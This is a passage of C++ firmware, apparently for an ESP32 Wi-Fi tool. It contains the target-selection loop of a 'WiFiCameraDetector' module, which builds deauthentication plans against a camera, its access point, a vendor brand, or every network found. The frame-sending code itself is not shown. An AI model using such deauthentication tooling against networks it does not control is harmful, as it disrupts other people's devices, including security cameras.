        buildDeauthPlan(uiSnapshot, count, pending, false, individualPlan);
        // In "Any Device" mode there is no meaningful brand to sweep (vendor is
        // Unknown), so brand scope is disabled -- only this-device / this-AP.
        brandAvailable = activeFilter != FILTER_ALL &&
                         strcmp(pending.vendor, "Camera") != 0;
        if (brandAvailable)
          buildDeauthPlan(uiSnapshot, count, pending, true, brandPlan);
        else
          memset(&brandPlan, 0, sizeof(brandPlan));
        brandAvailable = brandAvailable && brandPlan.count > 0;
        // Cross-AP sweep over the whole filtered snapshot, ready as scope 4.
        buildAllFoundPlan(uiSnapshot, count, allFoundPlan);
        scopeChoice = 0;
        choosingScope = true;
        drawDeauthScope(pending, brandPlan, allFoundPlan, scopeChoice,
                        brandAvailable);
        #ifndef SINGLE_BUTTON_NAV
          releaseControls();
        #endif
      }
      else {
        showError("No AP link observed yet. Generate camera traffic and retry.");
        delay(1200);
        redraw = true;
      }
    }
    if (static_cast<int32_t>(millis() - nextRefresh) >= 0) {
      nextRefresh = millis() + CHANNEL_DWELL_MS;
      redraw = true;
    }
    if (error == ESP_OK && redraw && !confirming && !choosingScope) {
      drawDeauthList(selected);
      drawnRevision = revision;
    }
    delay(5);
  }

  stopPassiveScan();
  releaseControls();
  display_obj.tft.setTextDatum(TL_DATUM);
  display_obj.tft.setTextWrap(false);
  display_obj.tft.setTextSize(1);
  return accepted;
}

}  // namespace WiFiCameraDetector

#else

namespace WiFiCameraDetector {
void run(bool, uint8_t) {}
bool selectDeauthTarget(DeauthTarget&, uint8_t) { return false; }
void huntCamera(uint8_t) {}
}

#endif
